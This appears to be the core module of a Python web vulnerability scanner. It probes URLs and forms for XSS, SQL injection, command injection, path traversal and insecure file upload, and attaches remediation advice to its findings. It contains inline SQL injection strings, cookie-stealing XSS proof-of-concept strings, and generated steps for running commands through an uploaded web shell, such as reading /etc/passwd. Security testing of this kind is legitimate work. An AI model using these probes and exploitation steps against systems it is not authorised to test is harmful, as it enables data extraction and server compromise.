import requests
from requests.exceptions import RequestException
from urllib.parse import urlparse, parse_qs
import time
import logging
from typing import List, Dict, Optional, Tuple
from tqdm import tqdm

from config import USER_AGENT, DEFAULT_TIMEOUT, REQUEST_DELAY, SEVERITY_HIGH, SEVERITY_MEDIUM, SEVERITY_LOW
from payloads import (
    XSS_PAYLOADS, XSS_TEST_MARKER,
    SQLI_ERROR_PAYLOADS, SQLI_TIME_BASED_PAYLOADS,
    COMMAND_INJECTION_PAYLOADS, PATH_TRAVERSAL_PAYLOADS,
    FILE_UPLOAD_TEST_CASES, get_payloads_by_type
)
from detectors import (
    detect_reflected_xss, detect_sqli_error, detect_sqli_time_based,
    detect_command_injection, detect_path_traversal,
    detect_file_upload_vulnerability
)
from remediation import add_remediation_to_finding


class VulnerabilityScanner:
    
    def __init__(self, enable_time_based_tests: bool = False):
        """
        Initialize scanner
        
        Args:
            enable_time_based_tests: Enable time-based blind SQLi tests (slower)
        """
        self.enable_time_tests = enable_time_based_tests
        self.results: List[Dict] = []
        
        # Session configuration
        self.session = requests.Session()
        self.session.headers.update({'User-Agent': USER_AGENT})
        
        logging.info(f"Scanner initialized (time-based tests: {enable_time_based_tests})")
    
    def _request(self, method: str, url: str, params: dict = None, 
                 data: dict = None, files: dict = None) -> Tuple[int, str, str, dict]:
        """
        Make HTTP request
        
        Returns: (status_code, final_url, response_text, headers)
        """
        try:
            if method.lower() == 'get':
                resp = self.session.get(url, params=params, timeout=DEFAULT_TIMEOUT, allow_redirects=True)
            else:
                resp = self.session.post(url, data=data, params=params, files=files, 
                                        timeout=DEFAULT_TIMEOUT, allow_redirects=True)
            
            return resp.status_code, str(resp.url), resp.text, dict(resp.headers)
            
        except RequestException as e:
            logging.debug(f"Request error for {url}: {e}")
            return 0, url, '', {}
    
    def _request_baseline(self, method: str, url: str, params: dict = None, data: dict = None) -> float:
        """Get baseline response time"""
        start = time.time()
        try:
            self._request(method, url, params=params, data=data)
        except:
            pass
        return time.time() - start
    
    def _add_finding(self, vuln_type: str, url: str, **kwargs):
        """Add vulnerability finding with remediation"""
        finding = {
            'vulnerability': vuln_type,
            'url': url,
            **kwargs
        }
        # Add remediation recommendations
        finding = add_remediation_to_finding(finding)
        self.results.append(finding)
        logging.warning(f"[VULNERABILITY] {vuln_type} found at {url}")
    
    # ==================== XSS TESTING ====================
    
    def test_xss_url_path(self, url: str) -> None:
        """Test XSS in URL path (e.g., /page.php/PAYLOAD)"""
        from payloads import XSS_PATH_PAYLOADS
        
        # Test by appending payloads to the URL path
        for payload in XSS_PATH_PAYLOADS[:10]:
            injected = payload.replace('__INJECT__', XSS_TEST_MARKER) if '__INJECT__' in payload else payload
            
            # Append payload to URL path
            test_url = url.rstrip('/') + injected
            
            status, final_url, text, headers = self._request('get', test_url)
            
            if text:
                is_vuln, details = detect_reflected_xss(text, XSS_TEST_MARKER)
                if is_vuln:
                    # Generate PoC payload
                    if 'onerror' in payload.lower():
                        poc_payload = payload.replace(XSS_TEST_MARKER, 'alert("XSS")')
                    elif 'onload' in payload.lower():
                        poc_payload = payload.replace(XSS_TEST_MARKER, 'alert("XSS")')
                    elif 'confirm' in payload.lower():
                        poc_payload = payload.replace(XSS_TEST_MARKER, '"XSS"')
                    elif '<script>' in payload.lower():
                        poc_payload = payload.replace(XSS_TEST_MARKER, 'alert(document.cookie)')
                    else:
                        poc_payload = payload.replace(XSS_TEST_MARKER, 'alert("XSS")')
                    
                    poc_url = url.rstrip('/') + poc_payload
                    
                    self._add_finding(
                        'Cross-Site Scripting (XSS)',
                        final_url,
                        payload=injected,
                        poc_payload=poc_payload,
                        poc_url=poc_url,
                        severity=SEVERITY_HIGH,
                        details=details,
                        vector='URL path'
                    )
            
            if REQUEST_DELAY > 0:
                time.sleep(REQUEST_DELAY)
    
    def test_xss_url_param(self, url: str, param_name: str) -> None:
        """Test XSS in URL parameter"""
        for payload in XSS_PAYLOADS[:10]:  
            injected = payload.replace('__INJECT__', XSS_TEST_MARKER) if '__INJECT__' in payload else payload
            
            params = {param_name: injected}
            status, final_url, text, headers = self._request('get', url, params=params)
            
            if text:
                is_vuln, details = detect_reflected_xss(text, XSS_TEST_MARKER)
                if is_vuln:
                    # Generate a proof-of-concept payload that demonstrates actual exploit
                    # Use the same structure that worked, but with real exploit code
                    if 'onerror' in payload.lower():
                        # Event handler based XSS - most reliable
                        poc_payload = payload.replace(XSS_TEST_MARKER, "alert('XSS')")
                    elif 'onload' in payload.lower():
                        poc_payload = payload.replace(XSS_TEST_MARKER, "alert('XSS')")
                    elif '<script>' in payload.lower():
                        # Script tag based
                        poc_payload = payload.replace(XSS_TEST_MARKER, "alert(document.cookie)")
                    else:
                        # Fallback - generic alert
                        poc_payload = payload.replace(XSS_TEST_MARKER, "alert('XSS')")
                    
                    # Build actual exploitable URL
                    poc_url = url.split('?')[0] + '?' + param_name + '=' + poc_payload
                    
                    self._add_finding(
                        'Cross-Site Scripting (XSS)',
                        final_url,
                        param=param_name,
                        payload=injected,
                        poc_payload=poc_payload,
                        poc_url=poc_url,
                        severity=SEVERITY_HIGH,
                        details=details,
                        vector='URL parameter'
                    )
                    # Don't return - continue testing other payloads to find all XSS vectors
            
            if REQUEST_DELAY > 0:
                time.sleep(REQUEST_DELAY)
    
    def test_xss_form_field(self, action: str, method: str, base_data: dict, field_name: str) -> None:
        """Test XSS in form field"""
        for payload in XSS_PAYLOADS[:10]:
            injected = payload.replace('__INJECT__', XSS_TEST_MARKER) if '__INJECT__' in payload else payload
            
            data = base_data.copy()
            data[field_name] = injected
            
            # For GET forms, use params; for POST forms, use data
            if method.lower() == 'get':
                status, final_url, text, headers = self._request(method, action, params=data)
            else:
                status, final_url, text, headers = self._request(method, action, data=data)
            
            if text:
                is_vuln, details = detect_reflected_xss(text, XSS_TEST_MARKER)
                if is_vuln:
                    # Generate a proof-of-concept payload that demonstrates actual exploit
                    # Use the same structure that worked, but with real exploit code
                    if 'onerror' in payload.lower():
                        # Event handler based XSS - most reliable
                        poc_payload = payload.replace(XSS_TEST_MARKER, "alert('XSS')")
                    elif 'onload' in payload.lower():
                        poc_payload = payload.replace(XSS_TEST_MARKER, "alert('XSS')")
                    elif '<script>' in payload.lower():
                        # Script tag based
                        poc_payload = payload.replace(XSS_TEST_MARKER, "alert(document.cookie)")
                    else:
                        # Fallback - generic alert
                        poc_payload = payload.replace(XSS_TEST_MARKER, "alert('XSS')")
                    
                    self._add_finding(
                        'Cross-Site Scripting (XSS)',
                        final_url,
                        field=field_name,
                        payload=injected,
                        poc_payload=poc_payload,
                        severity=SEVERITY_HIGH,
                        details=details,
                        vector='Form field',
                        method=method.upper()
                    )
                    # Don't return - continue testing other payloads to find all XSS vectors
            
            if REQUEST_DELAY > 0:
                time.sleep(REQUEST_DELAY)
    
    # ==================== SQL INJECTION TESTING ====================
    
    def test_sqli_url_param(self, url: str, param_name: str) -> None:
        """Test SQL Injection in URL parameter"""
        # Get baseline for time-based tests
        baseline_time = self._request_baseline('get', url, params={param_name: 'test_value'})
        
        # Error-based SQLi
        for payload in SQLI_ERROR_PAYLOADS[:25]:
            params = {param_name: payload}
            status, final_url, text, headers = self._request('get', url, params=params)
            
            if text:
                is_vuln, signature = detect_sqli_error(text)
                if is_vuln:
                    # Don't report error-based detection - only report successful exploitations
                    pass
            
            if REQUEST_DELAY > 0:
                time.sleep(REQUEST_DELAY)
        
        # Time-based SQLi (if enabled)
        if self.enable_time_tests:
            for payload in SQLI_TIME_BASED_PAYLOADS[:5]:
                params = {param_name: payload}
                
                start = time.time()
                status, final_url, text, headers = self._request('get', url, params=params)
                elapsed = time.time() - start
                
                is_vuln, details = detect_sqli_time_based(elapsed, baseline_time)
                if is_vuln:
                    self._add_finding(
                        'SQL Injection',
                        final_url,
                        param=param_name,
                        payload=payload,
                        severity=SEVERITY_HIGH,
                        detection_method='Time-based blind',
                        elapsed_time=f"{elapsed:.2f}s",
                        details=details,
                        vector='URL parameter'
                    )
                    # Continue testing to find all vulnerable payloads
                
                if REQUEST_DELAY > 0:
                    time.sleep(REQUEST_DELAY)
    
    def test_sqli_form_field(self, action: str, method: str, base_data: dict, field_name: str) -> None:
        """Test SQL Injection in form field"""
        baseline_time = self._request_baseline(method, action, data={**base_data, field_name: 'test_value'})
        
        # First, test for basic SQL injection vulnerability with simple payloads
        simple_payloads = ["'", '"', '\\']
        vulnerability_confirmed = False
        
        for payload in simple_payloads:
            data = base_data.copy()
            data[field_name] = payload
            
            if method.lower() == 'get':
                status, final_url, text, headers = self._request(method, action, params=data)
            else:
                status, final_url, text, headers = self._request(method, action, data=data)
            
            if text:
                is_vuln, signature = detect_sqli_error(text)
                if is_vuln:
                    vulnerability_confirmed = True
                    # Don't report yet - wait to see if we can successfully exploit it
                    break  # Found the vulnerability, now test exploitation
        
        # If vulnerability is confirmed, test UNION-based data extraction first
        if vulnerability_confirmed:
            from payloads import SQLI_UNION_PAYLOADS
            from detectors import detect_sqli_union
            
            for union_payload, expected_marker in SQLI_UNION_PAYLOADS[:15]:
                data_union = base_data.copy()
                data_union[field_name] = union_payload
                
                if method.lower() == 'get':
                    status_union, url_union, text_union, _ = self._request(method, action, params=data_union)
                else:
                    status_union, url_union, text_union, _ = self._request(method, action, data=data_union)
                
                if text_union and expected_marker:
                    # First check if it caused an error (don't report false positives)
                    has_error = any(sig in text_union.lower() for sig in ['error', 'syntax', 'exception', 'warning', 'fatal'])
                    
                    if not has_error:
                        is_vuln, extracted_data = detect_sqli_union(text_union, expected_marker)
                        if is_vuln:
                            self._add_finding(
                                'SQL Injection',
                                url_union,
                                field=field_name,
                                payload=union_payload,
                                severity=SEVERITY_HIGH,
                                detection_method='UNION-based (data extraction confirmed)',
                                payload_type="Data extraction",
                                impact=f"UNION-based SQL injection CONFIRMED - Successfully extracted marker value: {expected_marker}",
                                vector='Form field',
                                method=method.upper(),
                                exploitation_status="✓ Successfully exploited - data extraction confirmed",
                                extracted_data=extracted_data
                            )
                elif text_union and not expected_marker:
                    # First check if it caused an error
                    has_error = any(sig in text_union.lower() for sig in ['error', 'syntax', 'exception', 'warning', 'fatal'])
                    
                    # Check if response looks like it contains DB info (version, table names, etc.) WITHOUT errors
                    db_indicators = ['mysql', 'mariadb', 'postgres', 'information_schema']
                    if not has_error and any(indicator in text_union.lower() for indicator in db_indicators):
                        # Look for actual version numbers or table names (not error messages)
                        import re
                        version_match = re.search(r'(\d+\.\d+\.\d+)', text_union)
                        if version_match:
                            snippet = version_match.group(1)
                            self._add_finding(
                                'SQL Injection',
                                url_union,
                                field=field_name,
                                payload=union_payload,
                                severity=SEVERITY_HIGH,
                                detection_method='UNION-based (data extraction confirmed)',
                                payload_type="Database enumeration",
                                impact=f"UNION-based SQL injection CONFIRMED - Database version extracted: {snippet}",
                                vector='Form field',
                                method=method.upper(),
                                exploitation_status="✓ Successfully exploited - database version extracted",
                                extracted_data=snippet
                            )
                
                if REQUEST_DELAY > 0:
                    time.sleep(REQUEST_DELAY)
        
        # Then test boolean-based exploitation with multiple payloads
        if vulnerability_confirmed:
            boolean_test_payloads = [
                ("test' OR '1'='1", "test' OR '1'='2"),
                ("' OR 1=1--", "' OR 1=2--"),
                ("' OR '1'='1'--", "' OR '1'='2'--"),
                ("1' OR '1'='1", "1' OR '1'='2"),
                ("OR 1=1--", "OR 1=2--"),
                ("') OR '1'='1'--", "') OR '1'='2'--"),
                ("1 OR 1=1", "1 OR 1=2"),
            ]
            
            for true_payload, false_payload in boolean_test_payloads:
                # Test TRUE condition
                data_true = base_data.copy()
                data_true[field_name] = true_payload
                
                if method.lower() == 'get':
                    status_true, url_true, text_true, _ = self._request(method, action, params=data_true)
                else:
                    status_true, url_true, text_true, _ = self._request(method, action, data=data_true)
                
                # Test FALSE condition  
                data_false = base_data.copy()
                data_false[field_name] = false_payload
                
                if method.lower() == 'get':
                    status_false, url_false, text_false, _ = self._request(method, action, params=data_false)
                else:
                    status_false, url_false, text_false, _ = self._request(method, action, data=data_false)
                
                # Check if responses are different (exploitation successful)
                if text_true and text_false:
                    # Check for successful exploitation indicators
                    true_has_error = any(sig in text_true.lower() for sig in ['error', 'syntax', 'mysql', 'mariadb', 'warning', 'fatal'])
                    false_has_error = any(sig in text_false.lower() for sig in ['error', 'syntax', 'mysql', 'mariadb', 'warning', 'fatal'])
                    
                    # Success if TRUE doesn't error but produces different output than FALSE
                    if not true_has_error and (len(text_true) != len(text_false) or status_true != status_false):
                        self._add_finding(
                            'SQL Injection',
                            url_true,
                            field=field_name,
                            payload=true_payload,
                            severity=SEVERITY_HIGH,
                            detection_method='Boolean-based (confirmed exploitation)',
                            payload_type="Successful exploitation",
                            impact=f"Boolean-based SQL injection CONFIRMED - TRUE condition '{true_payload}' produces different result than FALSE condition '{false_payload}'. Data extraction possible.",
                            vector='Form field',
                            method=method.upper(),
                            exploitation_status="✓ Successfully exploited - data extraction/bypass confirmed"
                        )
                    # Also success if TRUE works (no error) and FALSE errors (different behavior)
                    elif not true_has_error and false_has_error:
                        self._add_finding(
                            'SQL Injection',
                            url_true,
                            field=field_name,
                            payload=true_payload,
                            severity=SEVERITY_HIGH,
                            detection_method='Boolean-based (confirmed exploitation)',
                            payload_type="Successful exploitation",
                            impact=f"Boolean-based SQL injection CONFIRMED - TRUE condition succeeds while FALSE condition errors. Logical bypass confirmed.",
                            vector='Form field',
                            method=method.upper(),
                            exploitation_status="✓ Successfully exploited - logic bypass confirmed"
                        )
        
        # Continue with other payload testing for coverage
        for payload in SQLI_ERROR_PAYLOADS[:25]:
            data = base_data.copy()
            data[field_name] = payload
            
            # For GET forms, use params; for POST forms, use data
            if method.lower() == 'get':
                status, final_url, text, headers = self._request(method, action, params=data)
            else:
                status, final_url, text, headers = self._request(method, action, data=data)
            
            if text:
                is_vuln, signature = detect_sqli_error(text)
                if is_vuln:
                    # Don't report failed attempts - only report successful exploitations
                    pass
            
            if REQUEST_DELAY > 0:
                time.sleep(REQUEST_DELAY)
        
        # Time-based (if enabled)
        if self.enable_time_tests:
            for payload in SQLI_TIME_BASED_PAYLOADS[:5]:
                data = base_data.copy()
                data[field_name] = payload
                
                start = time.time()
                # For GET forms, use params; for POST forms, use data
                if method.lower() == 'get':
                    status, final_url, text, headers = self._request(method, action, params=data)
                else:
                    status, final_url, text, headers = self._request(method, action, data=data)
                elapsed = time.time() - start
                
                is_vuln, details = detect_sqli_time_based(elapsed, baseline_time)
                if is_vuln:
                    self._add_finding(
                        'SQL Injection',
                        final_url,
                        field=field_name,
                        payload=payload,
                        severity=SEVERITY_HIGH,
                        detection_method='Time-based blind',
                        elapsed_time=f"{elapsed:.2f}s",
                        details=details,
                        vector='Form field',
                        method=method.upper()
                    )
                    # Continue testing to find all vulnerable payloads
                
                if REQUEST_DELAY > 0:
                    time.sleep(REQUEST_DELAY)
    
    # ==================== COMMAND INJECTION TESTING ====================
    
    def test_command_injection_param(self, url: str, param_name: str) -> None:
        """Test Command Injection in URL parameter"""
        for payload in COMMAND_INJECTION_PAYLOADS[:10]:
            params = {param_name: payload}
            status, final_url, text, headers = self._request('get', url, params=params)
            
            if text:
                is_vuln, signature = detect_command_injection(text)
                if is_vuln:
                    self._add_finding(
                        'Command Injection',
                        final_url,
                        param=param_name,
                        payload=payload,
                        severity=SEVERITY_HIGH,
                        signature=signature,
                        vector='URL parameter'
                    )
                    return
            
            if REQUEST_DELAY > 0:
                time.sleep(REQUEST_DELAY)
    
    # ==================== PATH TRAVERSAL TESTING ====================
    
    def test_path_traversal_param(self, url: str, param_name: str) -> None:
        """Test Path Traversal in URL parameter"""
        for payload in PATH_TRAVERSAL_PAYLOADS[:10]:
            params = {param_name: payload}
            status, final_url, text, headers = self._request('get', url, params=params)
            
            if text:
                is_vuln, signature = detect_path_traversal(text)
                if is_vuln:
                    self._add_finding(
                        'Path Traversal',
                        final_url,
                        param=param_name,
                        payload=payload,
                        severity=SEVERITY_HIGH,
                        signature=signature,
                        vector='URL parameter'
                    )
                    return
            
            if REQUEST_DELAY > 0:
                time.sleep(REQUEST_DELAY)
    
    # ==================== FILE UPLOAD TESTING ====================
    
    def test_file_upload(self, action: str, field_name: str, form_data: dict = None) -> None:
        """Test file upload vulnerability with comprehensive detection"""
        for test_case in FILE_UPLOAD_TEST_CASES:
            files = {
                field_name: (
                    test_case['filename'],
                    test_case['content'],
                    test_case['content_type']
                )
            }
            
            # Include other form fields (like submit button)
            data = form_data.copy() if form_data else {}
            # Remove the file field from data since it's in files
            data.pop(field_name, None)
            
            status, final_url, text, headers = self._request('post', action, data=data, files=files)
            
            # Enhanced detection with evidence collection
            is_vuln, evidence = detect_file_upload_vulnerability(text, status, test_case['filename'], test_case)
            
            if is_vuln:
                # Map risk level to severity
                risk_level = evidence.get('risk_level', 'UNKNOWN')
                if risk_level == 'CRITICAL':
                    severity = SEVERITY_HIGH
                elif risk_level == 'HIGH':
                    severity = SEVERITY_HIGH
                elif risk_level == 'MEDIUM':
                    severity = SEVERITY_MEDIUM
                else:
                    severity = SEVERITY_LOW
                
                # Build detailed evidence string
                evidence_details = "\n".join(evidence.get('indicators', []))
                
                # Build impact description
                category = evidence.get('category', 'Unknown file type')
                exploit_type = evidence.get('exploit_type', 'Unknown exploitation')
                impact = f"{risk_level} RISK: {category} uploaded successfully!\nExploitation: {exploit_type}"
                
                # Add upload path if discovered
                if evidence.get('upload_path'):
                    impact += f"\nDisclosed Path: {evidence['upload_path']}"
                if evidence.get('file_url'):
                    impact += f"\nFile URL: {evidence['file_url']}"
                
                # Generate Proof of Concept
                poc = self._generate_file_upload_poc(
                    test_case, 
                    evidence, 
                    final_url, 
                    field_name
                )
                
                self._add_finding(
                    'Insecure File Upload',
                    final_url,
                    field=field_name,
                    filename=test_case['filename'],
                    severity=severity,
                    details=evidence_details,
                    impact=impact,
                    vector='File upload field',
                    poc=poc,
                    evidence=evidence.get('response_snippet'),
                    verification=evidence.get('verification')
                )
            
            if REQUEST_DELAY > 0:
                time.sleep(REQUEST_DELAY)
    
    def _generate_file_upload_poc(self, test_case: dict, evidence: dict, url: str, field_name: str) -> str:
        """Generate detailed proof-of-concept for file upload vulnerability"""
        filename = test_case['filename']
        category = test_case.get('category', 'Unknown')
        risk = test_case.get('risk', 'UNKNOWN')
        exploit = test_case.get('exploit', 'File upload')
        
        poc = f"===== PROOF OF CONCEPT =====\n\n"
        poc += f"File Type: {category}\n"
        poc += f"Risk Level: {risk}\n"
        poc += f"Exploitation: {exploit}\n\n"
        
        poc += f"1. UPLOADED FILE DETAILS:\n"
        poc += f"   Filename: {filename}\n"
        poc += f"   Content-Type: {test_case.get('content_type', 'unknown')}\n"
        poc += f"   Upload Field: {field_name}\n"
        poc += f"   Target URL: {url}\n\n"
        
        poc += f"2. DETECTION EVIDENCE:\n"
        for indicator in evidence.get('indicators', []):
            poc += f"   {indicator}\n"
        
        if evidence.get('verification'):
            poc += f"\n   Verification: {evidence['verification']}\n"
        
        if evidence.get('upload_path'):
            poc += f"\n3. FILE LOCATION:\n"
            poc += f"   Upload Path: {evidence['upload_path']}\n"
            poc += f"   Potential Access URL: {url.rsplit('/', 1)[0]}/{evidence['upload_path']}\n"
        
        if evidence.get('file_url'):
            poc += f"   Direct URL: {evidence['file_url']}\n"
        
        poc += f"\n4. EXPLOITATION STEPS:\n"
        
        # Generate specific PoC based on file type
        ext = filename.split('.')[-1].lower()
        
        if ext in ['php', 'jsp', 'asp']:
            poc += f"   Step 1: Upload malicious {ext.upper()} file via:\n"
            poc += f"           POST {url}\n"
            poc += f"           Field: {field_name}={filename}\n\n"
            poc += f"   Step 2: Access uploaded file:\n"
            if evidence.get('upload_path'):
                poc += f"           GET {url.rsplit('/', 1)[0]}/{evidence['upload_path']}\n"
            else:
                poc += f"           GET {url.rsplit('/', 1)[0]}/uploads/{filename}\n"
                poc += f"           (or try: /files/{filename}, /upload/{filename})\n\n"
            poc += f"   Step 3: Execute commands:\n"
            if ext == 'php':
                poc += f"           {url.rsplit('/', 1)[0]}/uploads/{filename}?cmd=whoami\n"
                poc += f"           {url.rsplit('/', 1)[0]}/uploads/{filename}?cmd=cat+/etc/passwd\n"
            poc += f"\n   Result: Remote Code Execution on server\n"
        
        elif '.' in filename and filename.count('.') > 1:  # Double extension
            poc += f"   Step 1: Exploit double extension bypass:\n"
            poc += f"           Upload: {filename}\n"
            poc += f"           Server may parse as: .{ext} (executable)\n"
            poc += f"           But appears safe: .{filename.split('.')[-2]}\n\n"
            poc += f"   Step 2: Access uploaded file\n"
            poc += f"   Step 3: Server executes as {ext.upper()} script\n"
            poc += f"   Result: Extension filter bypassed -> RCE\n"
        
        elif ext in ['html', 'svg']:
            poc += f"   Step 1: Upload {ext.upper()} with embedded JavaScript\n"
            poc += f"   Step 2: Share file URL with victim\n"
            poc += f"   Step 3: Victim opens file in browser\n"
            poc += f"   Result: Stored XSS / Session hijacking\n"
        
        elif ext in ['bat', 'sh', 'exe']:
            poc += f"   Step 1: Upload malicious {ext.upper()} file\n"
            poc += f"   Step 2: Share file URL as 'legitimate' download\n"
            poc += f"   Step 3: Victim executes downloaded file\n"
            poc += f"   Result: Malware infection / System compromise\n"
        
        elif ext == 'xml':
            poc += f"   Step 1: Upload XML with XXE payload\n"
            poc += f"   Step 2: Server parses XML\n"
            poc += f"   Step 3: XXE extracts sensitive files (/etc/passwd)\n"
            poc += f"   Result: Information disclosure\n"
        
        else:
            poc += f"   Step 1: Upload {filename}\n"
            poc += f"   Step 2: Access via web browser\n"
            poc += f"   Step 3: Exploit based on file type\n"
        
        poc += f"\n5. CURL COMMAND TO REPRODUCE:\n"
        poc += f"   curl -X POST '{url}' \\\n"
        poc += f"        -F '{field_name}=@{filename}' \\\n"
        poc += f"        -H 'Content-Type: multipart/form-data'\n"
        
        poc += f"\n6. IMPACT ASSESSMENT:\n"
        poc += f"   Severity: {risk}\n"
        poc += f"   Attack Vector: File Upload\n"
        poc += f"   Consequences:\n"
        if risk == 'CRITICAL':
            poc += f"   - Remote Code Execution (RCE)\n"
            poc += f"   - Complete server compromise\n"
            poc += f"   - Data theft / modification\n"
            poc += f"   - Lateral movement to other systems\n"
        elif risk == 'HIGH':
            poc += f"   - Malware distribution\n"
            poc += f"   - Client-side attacks\n"
            poc += f"   - Reputation damage\n"
        elif risk == 'MEDIUM':
            poc += f"   - Stored XSS attacks\n"
            poc += f"   - Phishing campaigns\n"
            poc += f"   - Session hijacking\n"
        
        if evidence.get('response_snippet'):
            poc += f"\n7. RESPONSE EVIDENCE:\n"
            poc += f"   Server Response: \"{evidence['response_snippet'][:200]}...\"\n"
        
        return poc
    
    # ==================== FORM TESTING ====================
    
    def test_form(self, form: Dict) -> None:
        """Comprehensive form testing"""
        action = form.get('action', '')
        method = form.get('method', 'get')
        inputs = form.get('inputs', [])
        
        if not action or not inputs:
            return
        
        # Build baseline data
        base_data = {inp['name']: inp.get('value', 'test') for inp in inputs}
        
        # Test each input field
        for inp in inputs:
            field_name = inp['name']
            field_type = inp['type']
            
            # Skip certain field types
            if field_type in ('submit', 'button', 'hidden'):
                continue
            
            # File upload testing
            if field_type == 'file':
                self.test_file_upload(action, field_name, base_data)
                continue
            
            # XSS testing
            self.test_xss_form_field(action, method, base_data, field_name)
            
            # SQLi testing
            self.test_sqli_form_field(action, method, base_data, field_name)
    
    # ==================== MAIN SCAN FUNCTION ====================
    
    def scan(self, urls: List[str], forms: List[Dict]) -> List[Dict]:
        """
        Main scanning function
        
        Args:
            urls: List of URLs to scan
            forms: List of forms to scan
        
        Returns: List of vulnerability findings
        """
        logging.info(f"Starting vulnerability scan on {len(urls)} URLs and {len(forms)} forms")
        
        # Scan URL parameters
        logging.info("Scanning URL parameters...")
        for url in tqdm(urls, desc="URL Parameter Scan"):
            # Test path-based XSS first (e.g., /page.php/PAYLOAD)
            try:
                self.test_xss_url_path(url)
            except Exception as e:
                logging.debug(f"Error scanning URL path {url}: {e}")
            
            parsed = urlparse(url)
            if parsed.query:
                try:
                    params = parse_qs(parsed.query)
                    for param_name in params.keys():
                        # XSS
                        self.test_xss_url_param(url, param_name)
                        # SQLi
                        self.test_sqli_url_param(url, param_name)
                        # Command Injection
                        self.test_command_injection_param(url, param_name)
                        # Path Traversal
                        self.test_path_traversal_param(url, param_name)
                except Exception as e:
                    logging.debug(f"Error scanning URL {url}: {e}")
        
        # Scan forms
        logging.info("Scanning forms...")
        for form in tqdm(forms, desc="Form Scan"):
            try:
                self.test_form(form)
            except Exception as e:
                logging.debug(f"Error scanning form {form.get('action', 'unknown')}: {e}")
        
        logging.info(f"Scan complete. Found {len(self.results)} vulnerabilities.")
        return self.results
